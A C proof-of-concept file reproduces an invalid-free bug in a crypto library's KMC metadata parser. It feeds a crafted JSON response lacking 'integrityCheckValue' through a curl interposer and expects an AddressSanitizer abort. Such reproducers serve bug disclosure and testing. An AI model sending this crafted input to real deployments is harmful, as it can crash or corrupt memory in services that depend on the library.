/*
 * PoC: Invalid free / memory corruption in KMC metadata parsing.
 *
 * Trigger: Provide JSON with a "metadata" field missing "integrityCheckValue".
 * The parser advances the `metadata` pointer then calls free(metadata) on a
 * shifted pointer (not the original allocation).
 *
 * Run under ASan with the curl interposer preloaded:
 *   POC_CURL_RESPONSE='{"metadata":"keyRef:abc,"}' LD_PRELOAD=./poc_curl_interposer.so ./bin/ut_kmc_metadata_invalid_free_poc
 */

#include "crypto.h"
#include "cryptography_interface.h"

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

static void die_if(int cond, const char *msg, int32_t status)
{
    if (cond)
    {
        fprintf(stderr, "FATAL: %s (status=%d)\n", msg, (int)status);
        exit(2);
    }
}

int main(void)
{
    int32_t status = CRYPTO_LIB_SUCCESS;

    /* Minimal KMC crypto service configuration (values are not used due to LD_PRELOAD interposer). */
    status = Crypto_Config_Kmc_Crypto_Service(
        (char *)"https",              /* protocol */
        (char *)"example.invalid",     /* hostname */
        443,                           /* port */
        (char *)"crypto-service",      /* app uri */
        (char *)"unused-ca-bundle",    /* ca bundle */
        (char *)"unused-ca-path",      /* ca path */
        CRYPTO_TRUE,                   /* ignore hostname validation */
        (char *)"unused-client-cert",  /* client cert */
        (char *)"PEM",                 /* client cert type */
        (char *)"unused-client-key",   /* client key */
        (char *)NULL,                  /* key pass */
        (char *)NULL                   /* issuer cert */
    );
    die_if(status != CRYPTO_LIB_SUCCESS, "Crypto_Config_Kmc_Crypto_Service failed", status);

    CryptographyInterface kmc_if = get_cryptography_interface_kmc_crypto_service();
    die_if(kmc_if == NULL, "get_cryptography_interface_kmc_crypto_service returned NULL", -1);

    status = kmc_if->cryptography_init();
    die_if(status != CRYPTO_LIB_SUCCESS, "kmc cryptography_init failed", status);

    status = kmc_if->cryptography_config();
    die_if(status != CRYPTO_LIB_SUCCESS, "kmc cryptography_config failed", status);

    /* Ensure interposer uses the intended deterministic response. */
    setenv("POC_CURL_RESPONSE", "{\"metadata\":\"keyRef:abc,\"}", 1);

    SecurityAssociation_t sa;
    memset(&sa, 0, sizeof(sa));
    strncpy((char *)sa.ak_ref, "kmc/test/auth-key", sizeof(sa.ak_ref) - 1);

    uint8_t data_in[4]  = {0x41, 0x42, 0x43, 0x44};
    uint8_t data_out[4] = {0};
    uint8_t aad[1]      = {0x00};
    uint8_t mac[16]     = {0};

    /* Expected: ASan abort due to invalid free in KMC metadata parsing. */
    status = kmc_if->cryptography_authenticate(
        data_out,
        sizeof(data_out),
        data_in,
        sizeof(data_in),
        NULL,
        0,
        &sa,
        NULL,
        0,
        mac,
        (uint32_t)sizeof(mac),
        aad,
        (uint32_t)sizeof(aad),
        0,
        CRYPTO_MAC_CMAC_AES256,
        NULL);

    fprintf(stderr, "cryptography_authenticate returned status=%d (if ASan did not abort)\n", (int)status);
    return 0;
}

